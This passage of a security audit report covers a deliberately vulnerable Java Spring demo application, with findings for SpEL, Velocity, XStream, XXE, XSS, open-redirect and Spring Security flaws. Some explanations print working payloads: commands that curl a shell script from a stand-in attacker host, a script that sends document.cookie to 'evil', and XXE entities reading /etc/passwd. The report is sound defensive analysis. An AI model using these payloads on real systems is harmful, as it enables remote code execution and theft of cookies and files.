- **Explanation**: The `template` request parameter is bound directly from user input (unannotated Spring MVC parameter) and passed unfiltered to `Velocity.evaluate()`, which parses and executes it as a full Velocity template. Velocity directives and reflection allow arbitrary Java method invocation, so an attacker can achieve unauthenticated remote code execution with a payload such as:
  `?template=#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("curl http://attacker/shell.sh -o /tmp/s.sh")`
  This enables full server compromise (command execution, file read/write, reverse shell) under the privileges of the application server. The endpoint requires no authentication, making it trivially exploitable by any remote attacker.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Expression Language Injection) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled request parameter `value` is parsed and evaluated directly by `SpelExpressionParser` with the default (root) evaluation context, which allows type references and method invocation. An attacker sends a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec('curl http://evil/shell')` (or `new java.lang.ProcessBuilder(...).start()`) to execute arbitrary operating-system commands on the server, resulting in full remote code execution. No authentication check is shown on the endpoint, so any unauthenticated user can trigger it.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917 (Expression Language Injection) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: Although a `TemplateParserContext` is used, the attacker fully controls the template string, so they simply wrap their payload in `#{ }`. Because evaluation uses a `StandardEvaluationContext` (which permits `T()` type references, constructors, and arbitrary method calls), a request like `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('open -a Calculator')}` executes arbitrary commands on the host — unauthenticated remote code execution identical in impact to vuln1. Using `SimpleEvaluationContext` as done in the `/spel/sec` endpoint (which blocks type references and constructor invocation) is the correct mitigation.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via Spring view redirect prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly to the Spring `"redirect:"` prefix with no validation. A request such as `/urlRedirect/redirect?url=https://evil.example.com` makes Spring issue a redirect to the attacker-controlled external site. Attackers abuse this in phishing campaigns that leverage the trusted application's domain (e.g., `https://trusted.com/urlRedirect/redirect?url=https://evil.com`), and it can also be used to bypass URL filters or steal OAuth/token flows that validate the redirect target by domain prefix.

### [HIGH] Open redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is placed verbatim into the HTTP `Location` header. Because the value is fully attacker-controlled and never validated, `/urlRedirect/setHeader?url=https://evil.example.com` returns a 301 redirect to any external host. Since 301 responses are aggressively cached by browsers, victims who click a crafted link may be permanently pinned to a malicious domain, amplifying phishing impact. Header values are also only sanitized for CRLF by the servlet container, so the endpoint relies entirely on container-level filtering.

### [HIGH] Open redirect via `sendRedirect` with unvalidated input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` is called with the raw user-supplied `url` parameter. Any absolute URL (e.g., `https://evil.example.com`) or protocol-relative URL (`//evil.example.com`) supplied by the attacker results in a server-issued 302 redirect to that target. This enables phishing from the trusted domain and can defeat allowlist-based defenses in downstream systems that only check the initial referring/redirecting host.

### [MEDIUM] Forward to arbitrary user-controlled path allows access to protected internal resources
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-552
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: Although `forward` cannot redirect to external hosts, `getRequestDispatcher()` accepts any application-relative path supplied by the user. An attacker can forward the request to internal resources that are not directly reachable through the servlet mapping or that are normally protected by front-controller/filters — e.g., `/urlRedirect/forward?url=/WEB-INF/web.xml` or forwarding to admin-only controller paths, since the forward is dispatched server-side and may bypass filters mapped on the original URL pattern. This enables information disclosure of configuration files and potential bypass of access controls on internal endpoints.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS — unvalidated user input returned directly in HTTP response
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no HTML output encoding. Since the method returns `String` with `@ResponseBody`, Spring renders it as `text/html`, so a victim visiting `/xss/reflect?xss=<script>alert(1)</script>` (or any crafted payload, e.g. `<img src=x onerror=...>`) executes attacker-controlled JavaScript in the context of the application origin. This enables session/cookie theft, credential harvesting, and defacement, and can be weaponized via a crafted link sent to a victim.

### [MEDIUM] Stored XSS via attacker-controlled Cookie value rendered unencoded
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44, 57-58`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
```
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `/xss/stored/store` endpoint writes the raw `xss` parameter into a cookie without validation, and `/xss/stored/show` reflects the cookie value back into the HTML response without encoding. An attacker injects a payload once (e.g., `GET /xss/stored/store?xss=<script>fetch('//evil/'+document.cookie)</script>`), and the payload persists in the victim's cookie and executes every time the victim visits `/xss/stored/show`. Because the payload is stored client-side, the attack is persistent per-victim and does not require re-sending the malicious link. Note also that `new Cookie("xss", xss)` with values containing spaces or special characters can throw or produce malformed `Set-Cookie` headers (response splitting risk depends on the container), but the primary exploitable issue is the unencoded reflection.

The `safe` endpoint (lines 65-69) correctly encodes output and is not vulnerable.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes an attacker-controlled XML request body (`POST /xstream` with `Content-Type: application/xml`) using XStream configured with `AnyTypePermission.ANY`, which disables XStream's security framework and allows arbitrary class instantiation during deserialization. An attacker can submit a crafted XML payload using known XStream gadget chains (e.g., `ProcessBuilder`, `EventHandler`, or imageio/dynamic-proxy gadgets depending on the classpath) to achieve unauthenticated Remote Code Execution on the server. Because the code explicitly grants permission for any type, this is exploitable regardless of the XStream library version — even versions that include the default security framework (≥1.4.10) are bypassed by this configuration, contradicting the comment suggesting upgrading to 1.4.11 fixes the issue. Impact is full server compromise: arbitrary command execution, file read/write, and lateral movement within the network.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in `/xxe/xmlReader/vuln` via unhardened SAX XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: User-controlled POST body is parsed by an `XMLReader` with default settings, so external entities and DTDs are processed. An attacker can submit a DOCTYPE with an external entity (`file:///etc/passwd`, `http://internal-host/`) to read local files or perform SSRF. Depending on parser behavior the entity content may be reflected or exfiltrated out-of-band.

### [HIGH] XXE in `/xxe/SAXBuilder/vuln` via JDOM2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated without disabling DTDs/external entities. A request body containing a malicious DOCTYPE lets an attacker read arbitrary local files or trigger SSRF to internal services.

### [HIGH] XXE in `/xxe/SAXReader/vuln` via dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default configuration resolves external entities from attacker-supplied XML, enabling local file disclosure and SSRF against internal network resources.

### [HIGH] XXE in `/xxe/SAXParser/vuln` via unhardened SAXParserFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No features (`disallow-doctype-decl`, external-entity disables) are set on the factory, so DTDs and external entities are processed. Attacker-supplied XML can read files (`file://`) or make requests to internal hosts (SSRF).

### [HIGH] XXE in `/xxe/Digester/vuln` via Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` wraps a SAX parser with default (entity-resolving) configuration and parses untrusted input, allowing arbitrary file read and SSRF through external entity definitions.

### [HIGH] XXE with response reflection in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The DOM parser processes external entities and the resolved entity content is written back into the HTTP response via `getTextContent()`. This is a directly exploitable, non-blind XXE: an attacker sends `<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>` and receives the file contents in the response. Additionally, line 259 returns raw exception text (`return e.toString();`), leaking internal error details to attackers.

### [HIGH] XXE via XInclude in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled and no entity-hardening features are set, so an attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` (or external entities) to read local files or reach internal services; resolved content is logged via the `response()` helper, supporting out-of-band exfiltration.

### [HIGH] XXE in `/xxe/XMLReader/vuln` via SAXParser-derived XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from an unhardened `SAXParserFactory` resolves external entities in the attacker-controlled body, enabling local file disclosure and SSRF.

### [HIGH] XXE in `/xxe/DocumentHelper/vuln` via dom4j `DocumentHelper.parseText`
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` parses attacker-controlled XML with default entity resolution. On dom4j versions below 2.1.1 (as indicated by the in-code comment), external entities are processed, allowing arbitrary file read and SSRF. Exploitation depends on the dom4j dependency version; if the project pins dom4j < 2.1.1 this is directly exploitable.

### [HIGH] XXE in `/xxe/xmlbeam/vuln` via XMLBeam projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `@ProjectedPayload`/`@XBRead` endpoint is vulnerable to CVE-2018-1259: XMLBeam's default unmarshaller does not disable external entities, so a crafted XML body with a DOCTYPE and external entity is resolved when `getUserName()` is evaluated. The extracted value is reflected in the HTTP response (`hello, %s!`), making this a non-blind XXE that yields direct readback of local files (`file:///etc/passwd`) or SSRF against internal services.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX upload parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and passes its raw stream directly to `XSSFWorkbook`, which internally parses the OOXML package's XML parts (e.g. `[Content_Types].xml`, `.rels`) with a parser that does not disable external entity resolution. An attacker crafts a malicious `.xlsx` (a ZIP containing XML with an external DTD/ENTITY, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL) and uploads it. On vulnerable poi-ooxml versions (≤ 3.10, as noted in the file's own header comment), this allows:
  - **Local file disclosure** — reading arbitrary files from the server.
  - **SSRF** — forcing the server to make requests to internal endpoints (cloud metadata services, internal admin panels).
  - **DoS** — via entity expansion ("billion laughs") in versions ≤ 3.14.

  The fix is to upgrade poi-ooxml to 3.15+ (or explicitly configure a hardening `XMLHelper`/disable DTDs), and the workbook should also be closed in a `try-with-resources` block.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection in xlsx file parsing via vulnerable xlsx-streamer library
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint parses a user-supplied `.xlsx` file with `com.monitorjbl.xlsx.StreamingReader`. Versions of xlsx-streamer prior to 2.1.0 do not disable external entity resolution when unzipping and parsing the embedded XML parts (e.g., `xl/workbook.xml`) of the OOXML archive. An attacker uploads a malicious `.xlsx` whose embedded XML contains a DTD with an external entity (`<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL). When the file is parsed, the XML parser resolves the entity, allowing the attacker to read arbitrary local files on the server, perform SSRF against internal services, or cause a denial of service via entity expansion (billion laughs). The class's own documentation comment confirms this is an XXE vulnerability in this library version, fixable only by upgrading xlsx-streamer to 2.1.0 or later (or explicitly hardening the underlying XML parser).

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Authorization bypass via regex matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The code itself is annotated as the vulnerable pattern of CVE-2022-22978. `RegexRequestMatcher` uses `Pattern.matches` where `.` does not match line terminators. An attacker can bypass the `denyAll()` rule by sending a URL containing a URL-encoded newline, e.g. `GET /black_path%0a` or `/black_path\n/secret`. The servlet container normalizes/decodes the `%0a` so the request still routes to the protected resource, but the regex fails to match, so the request falls through to `anyRequest().authenticated()` instead of being denied — a protected "black path" becomes accessible to any authenticated (or, combined with the `noNeedLoginUrl` whitelist, potentially unauthenticated) user.

### [HIGH] Hardcoded plaintext credentials without password encoder
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Valid usernames and passwords are hardcoded in source and will also end up in version control, build artifacts, and decompiled binaries. Anyone with access to the repository or the packaged JAR obtains valid ADMIN credentials. Additionally, no `PasswordEncoder` is configured, so passwords are compared/stored as plaintext rather than salted hashes. An attacker logging in as `admin/admin123` gains full administrative access to the application.

### [MEDIUM] CSRF protection disabled by default and globally switchable off
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
- **Explanation**: CSRF enforcement is controlled by a single configuration flag whose fallback default is `false`. If the property is missing from the configuration (e.g., a profile or environment file omits it), the `csrfRequestMatcher` returns `false` for every request (line 53-55), silently disabling CSRF protection for the whole application. Any state-changing endpoint (POST forms, `/logout`, etc.) then becomes exploitable via cross-site request forgery against authenticated users, since the `CookieCsrfTokenRepository` token is never validated. A security control should fail closed, not default to off.

### [MEDIUM] CSRF protection scoped only to configured HTTP methods
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:42-56`
- **CWE**: CWE-352
- **Evidence**:
```
@Value("${joychou.security.csrf.method}")
private String[] csrfMethod = {"POST"};
...
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The CSRF `RequestMatcher` validates the token only for the HTTP methods listed in `csrfMethod` (defaulting to `POST` only). Any state-changing endpoint reachable via PUT, PATCH, or DELETE (common in REST APIs) is exempt from CSRF validation, so an attacker can forge cross-site PUT/DELETE requests with the victim's cookies and perform unauthorized state changes. The matcher should apply CSRF checks to all unsafe methods by default.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
